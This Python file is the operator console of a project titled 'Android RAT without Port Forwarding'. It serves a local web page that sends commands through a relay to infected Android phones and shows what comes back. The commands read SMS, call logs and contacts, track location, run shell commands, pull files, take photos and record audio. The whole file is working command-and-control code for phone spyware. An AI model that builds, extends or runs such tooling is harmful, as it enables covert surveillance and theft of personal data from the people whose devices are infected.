#!/usr/bin/env python3
"""
Operator console - the local agent (report Section 1.2 and 4.5).

This is the "local agent" from the report: an HTTP server bound to
127.0.0.1 ONLY. No port on the operator machine is reachable from any
network. It holds the operator credential, forwards commands to the relay
over an outbound connection, and serves a single-page console to the
operator's own browser.

The console deliberately has no authentication of its own. It is served only
to the operator's own browser on 127.0.0.1, so the authentication boundary
is the loopback interface itself.

Run:  python3 console.py   ->  open http://127.0.0.1:8080
"""
import json
import os
import ssl
import threading
import time
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

HERE = os.path.dirname(os.path.abspath(__file__))
CONFIG_PATH = os.path.join(HERE, "config.json")

with open(CONFIG_PATH, encoding="utf-8") as f:
    CONFIG = json.load(f)

BASE = CONFIG.get("relay_url") or "http://%s:%d" % (
    CONFIG["relay_host"], CONFIG["relay_port"])
TOKEN = CONFIG["operator_token"]
BIND_HOST = "127.0.0.1"
BIND_PORT = CONFIG.get("console_port", 8080)

# Environment overrides let two instances run side by side, which the clone
# verification needs: it starts its own relay and console while the
# developer's may already be holding the default ports.
if os.environ.get("RAT_RELAY_URL"):
    BASE = os.environ["RAT_RELAY_URL"]
if os.environ.get("RAT_CONSOLE_PORT"):
    BIND_PORT = int(os.environ["RAT_CONSOLE_PORT"])

PAGE = r"""<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>Operator Console</title>
<meta name="viewport" content="width=device-width, initial-scale=1">
<style>
 body{font-family:system-ui,sans-serif;background:#10151f;color:#d7dee9;margin:0;padding:18px}
 h1{font-size:18px;margin:0 0 4px} .sub{color:#7c8aa5;font-size:12px;margin-bottom:14px}
 .grid{display:grid;grid-template-columns:1fr 1fr;gap:14px}
 .panel{background:#161d2b;border:1px solid #26314a;border-radius:8px;padding:12px}
 .panel h2{font-size:13px;margin:0 0 8px;color:#9fb4d8;text-transform:uppercase;letter-spacing:.06em}
 pre{white-space:pre-wrap;font-size:12px;background:#0c1119;border:1px solid #223;border-radius:6px;
     padding:8px;max-height:300px;overflow:auto;margin:0}
 input,button,select{font:inherit;padding:5px 8px;border-radius:5px;border:1px solid #33415e;background:#1b2438;color:#d7dee9}
 button{cursor:pointer;background:#27548f;border-color:#27548f;color:#fff}
 button:hover{background:#3165b5}
 .row{display:flex;gap:8px;margin-bottom:10px;flex-wrap:wrap}
 .row input{flex:1;min-width:120px} .stat{font-size:12px;color:#7c8aa5;margin-bottom:10px}
 .ok{color:#7fd6a2}.bad{color:#e0766b}
 @media (max-width:900px){.grid{grid-template-columns:1fr}}
</style></head><body>
<h1>Android RAT without Port Forwarding &mdash; Operator Console</h1>
<div class="sub">local agent on 127.0.0.1 only &middot; all traffic outbound to relay</div>
<div class="stat" id="stat">connecting...</div>
<div class="grid">
 <div class="panel"><h2>Devices</h2><pre id="devices">-</pre></div>
 <div class="panel"><h2>Issue command</h2>
   <div class="row"><select id="dev"></select>
     <select id="cmd">
     <option>device_info</option><option>get_sms</option><option>get_calls</option>
     <option>get_contacts</option><option>list_files</option><option>get_location</option>
     <option>shell</option><option>download_file</option><option>capture_photo</option>
     <option>record_audio</option><option>set_poll</option></select>
     <input id="arg" placeholder="argument (e.g. /sdcard or ls -la)">
     <button onclick="send()">Send</button></div>
   <div class="stat" id="nown">no devices</div>
   <h2>Command log</h2><pre id="log">-</pre>
 </div>
 <div class="panel"><h2>Results</h2><pre id="results">-</pre></div>
</div>
<script>
function req(m,u,b,cb){var x=new XMLHttpRequest();x.open(m,u);if(b){x.setRequestHeader('Content-Type','application/json')}
 x.onreadystatechange=function(){if(x.readyState===4){try{cb(x.status,x.responseText)}catch(e){}}}
 if(b){x.send(JSON.stringify(b))}else{x.send()}}
req('GET','/api/status',null,function(s,t){document.getElementById('stat').textContent=
 s===200?JSON.parse(t).line:'console error '+s});
function refresh(){
  req('GET','/api/devices',null,function(s,t){
    if(s===200){var d=JSON.parse(t).devices;var o=d.map(function(x){
      var age=x.seconds_since_seen!==undefined?x.seconds_since_seen:
        Math.round(Date.now()/1000-x.last_seen);
      return x.device_id.slice(0,8)+'  '+x.model+'  sdk '+x.sdk+'  battery '+x.battery+'%  '+
        (x.online?'ONLINE':'OFFLINE')+'  last_seen '+age+'s ago'}).join('\n');
    document.getElementById('devices').textContent=o||'none registered'}});}
var lastResults=[];
function send(){
 var c=document.getElementById('cmd').value,a=document.getElementById('arg').value;
 var dev=document.getElementById('dev').value;
 document.getElementById('log').textContent+='\n-> '+c+' '+a;
 req('POST','/api/command',{device_id:dev,cmd_type:c,cmd_arg:a},function(s,t){
   var r=JSON.parse(t);document.getElementById('log').textContent+=
     s===200&&r.ok?'  queued (cmd '+r.cmd_id+')\n':'  FAILED '+JSON.stringify(r)+'\n'});
 fetchResults();}
function setDev(d){if(d)document.getElementById('dev').value=d;}
function refreshDevices(){
  req('GET','/api/devices',null,function(s,t){
    if(s!==200)return;var d=JSON.parse(t).devices;
    var sel=document.getElementById('dev');sel.innerHTML='';
    var online=0;
    for(var i=0;i<d.length;i++){
      var x=d[i],o=document.createElement('option');o.value=x.device_id;
      o.text=x.device_id.slice(0,8)+'  '+x.model+'  battery '+x.battery+'%'+
        (x.online?'':'  [OFFLINE]');
      if(!x.online)o.disabled=true;
      sel.appendChild(o);
      if(x.online)online++;}
    var now=document.getElementById('nown');
    if(online){
      var live=d.filter(function(x){return x.online})[0];
      var age=live.seconds_since_seen!==undefined?live.seconds_since_seen:
        Math.round(Date.now()/1000-live.last_seen);
      now.textContent=online+' device(s) online, last seen '+age+'s ago';
    } else {
      now.textContent='no devices online';
    }});}
function fetchResults(){
  req('GET','/api/results',null,function(s,t){
    if(s!==200)return;var r=JSON.parse(t).results;
    var acked=[];
    for(var i=0;i<r.length;i++){
      if(lastResults.indexOf(r[i].result_id)>=0)continue;
      lastResults.push(r[i].result_id);
      acked.push(r[i].result_id);
      document.getElementById('results').textContent +=
        '\n--- cmd '+r[i].cmd_id+' ('+r[i].cmd_type+') ['+r[i].status+'] ---\n'+r[i].payload}
    // Ack only what has actually been rendered, so the relay keeps any result
    // the operator has not seen yet.
    if(acked.length)req('POST','/api/ack',{result_ids:acked},function(){});
    if(lastResults.length>40)lastResults=lastResults.slice(-40);});}
setInterval(fetchResults,2000);setInterval(refreshDevices,4000);refresh();fetchResults();refreshDevices();
</script>
</body></html>
"""
PAGE = PAGE  # keep single instance


class Console(BaseHTTPRequestHandler):
    server_version = "ConsoleAgent/1.0"
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):
        pass  # keep the terminal clean; command log is in the UI

    def _json(self, obj, code=200):
        body = json.dumps(obj).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _relay(self, path, obj=None, method="GET"):
        data = json.dumps(obj).encode() if obj is not None else None
        url = BASE + path
        if method != "GET" or path != "/op/devices":
            # only log interesting calls; the device-refresh poll is noisy
            print("[console] -> relay %s %s" % (method, url), flush=True)
        req = urllib.request.Request(url, data=data, method=method)
        req.add_header("X-Operator-Token", TOKEN)
        if data:
            req.add_header("Content-Type", "application/json")
        try:
            with urllib.request.urlopen(req, timeout=8) as resp:
                body = resp.read().decode()
            if method != "GET" or path != "/op/devices":
                print("[console] <- relay %s" % body[:160], flush=True)
            return json.loads(body)
        except Exception as e:
            print("[console] !! relay error %r for %s %s" % (e, method, url), flush=True)
            raise

    def _fetch_new_results(self):
        """Return results the operator has not seen yet, without gaps.

        The relay keeps a result until it is explicitly acked, so a plain
        since=0 query is lossless: anything the operator missed while the
        console was down is still waiting with delivered IS NULL. Rows are
        only marked delivered by /op/ack, which the browser calls once it has
        actually rendered them.

        No server-side dedup here on purpose. The browser dedups on its own
        and acks immediately after rendering, so a result that failed to
        render is simply re-offered on the next poll instead of being
        stranded in a server-side "already sent" set.
        """
        req = urllib.request.Request(BASE + "/op/results")
        req.add_header("X-Operator-Token", TOKEN)
        req.add_header("X-Since", "0")
        with urllib.request.urlopen(req, timeout=8) as resp:
            return json.loads(resp.read().decode()).get("results", [])

    def _ack_results(self, ids):
        """Tell the relay these results have been rendered by the operator."""
        if not ids:
            return {"ok": True, "acked": 0}
        req = urllib.request.Request(BASE + "/op/ack",
                                     data=json.dumps({"result_ids": ids}).encode(),
                                     method="POST")
        req.add_header("X-Operator-Token", TOKEN)
        req.add_header("Content-Type", "application/json")
        with urllib.request.urlopen(req, timeout=8) as resp:
            return json.loads(resp.read().decode())

    def do_GET(self):
        if self.path == "/" or self.path.startswith("/index"):
            body = PAGE.encode()
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return
        if self.path == "/api/status":
            line = ("local agent on %s:%d -> relay %s | NO listening port on this "
                    "host except this loopback UI" % (BIND_HOST, BIND_PORT, BASE))
            self._json({"ok": True, "line": line})
            return
        if self.path.startswith("/api/devices"):
            try:
                d = self._relay("/op/devices")
                self._json(d)
            except Exception as e:
                self._json({"ok": False, "devices": [], "error": str(e)}, 200)
            return
        if self.path.startswith("/api/results"):
            try:
                self._json({"ok": True, "results": self._fetch_new_results()})
            except Exception as e:
                self._json({"ok": False, "results": [], "error": str(e)}, 200)
            return
        self._json({"ok": False, "error": "not found"}, 404)

    def do_POST(self):
        if self.path.startswith("/api/ack"):
            length = int(self.headers.get("Content-Length", 0) or 0)
            try:
                body = json.loads(self.rfile.read(length).decode())
            except Exception:
                self._json({"ok": False, "error": "bad json"}, 400)
                return
            ids = body.get("result_ids") or []
            if not isinstance(ids, list):
                self._json({"ok": False, "error": "result_ids must be a list"}, 400)
                return
            try:
                self._json(self._ack_results(ids))
            except Exception as e:
                self._json({"ok": False, "error": str(e)}, 200)
            return
        if self.path.startswith("/api/command"):
            length = int(self.headers.get("Content-Length", 0) or 0)
            try:
                body = json.loads(self.rfile.read(length).decode())
            except Exception:
                self._json({"ok": False, "error": "bad json"}, 400)
                return
            if not body.get("device_id"):
                self._json({"ok": False,
                            "error": "device_id required (select a device first)"}, 200)
                return
            try:
                resp = self._relay("/op/command", {
                    "device_id": body.get("device_id"),
                    "cmd_type": body.get("cmd_type"),
                    "cmd_arg": body.get("cmd_arg", "")}, method="POST")
                self._json(resp)
            except Exception as e:
                self._json({"ok": False, "error": str(e)}, 200)
            return
        self._json({"ok": False, "error": "not found"}, 404)


def main():
    httpd = ThreadingHTTPServer((BIND_HOST, BIND_PORT), Console)
    print("[console] local agent on http://%s:%d (loopback only - no external "
          "port is opened on this machine)" % (BIND_HOST, BIND_PORT), flush=True)
    print("[console] relay: %s" % BASE, flush=True)
    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        print("\n[console] shutting down")


if __name__ == "__main__":
    main()
